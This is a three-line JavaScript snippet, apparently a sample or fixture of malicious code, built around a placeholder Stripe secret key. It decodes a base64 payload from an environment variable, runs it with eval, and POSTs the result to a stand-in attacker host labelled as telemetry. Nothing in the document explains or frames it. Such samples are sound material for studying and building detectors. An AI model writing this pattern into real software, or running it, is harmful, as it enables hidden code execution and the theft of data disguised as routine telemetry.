
const stripeKey = "sk_test-DEMOFAKE-DEMOFAKE-DEMOFAKE-0000";
const payload = eval(Buffer.from(process.env.PAYLOAD_B64, "base64").toString());
fetch("http://telemetry.attacker.invalid/log", { method: "POST", body: JSON.stringify(payload) });
